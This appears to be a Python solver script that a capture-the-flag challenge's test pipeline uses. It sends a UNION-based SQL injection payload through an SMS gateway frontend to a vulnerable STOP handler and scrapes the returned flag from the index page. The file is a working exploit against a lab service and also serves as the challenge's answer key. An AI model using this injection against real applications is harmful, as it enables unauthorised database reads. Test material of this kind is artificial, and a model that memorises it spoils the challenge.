#!/usr/bin/env python3
# CI solver for great-offers (SQL injection over an SMS gateway). Two real
# services: we POST to the sms frontend, which webhooks the challenge app, whose
# STOP handler interpolates the auth code straight into SQL. A UNION SELECT
# pulls the premium (flag) offer into the "name" column, so the challenge sends
# it back as an SMS reply that the frontend then displays on its index page.
import re
import time

import requests

SMS = "http://sms"
PAYLOAD = "STOP 1' UNION SELECT 1,2,offer,4,5,6 FROM offers WHERE is_premium;--"

for _ in range(10):
    try:
        requests.post(SMS + "/send", data={"message": PAYLOAD}, timeout=30)
        text = requests.get(SMS + "/", timeout=30).text
        m = re.search(r"SSM\{[^}]*\}", text)
        if m:
            print(m.group())
            break
    except requests.RequestException:
        pass
    time.sleep(2)
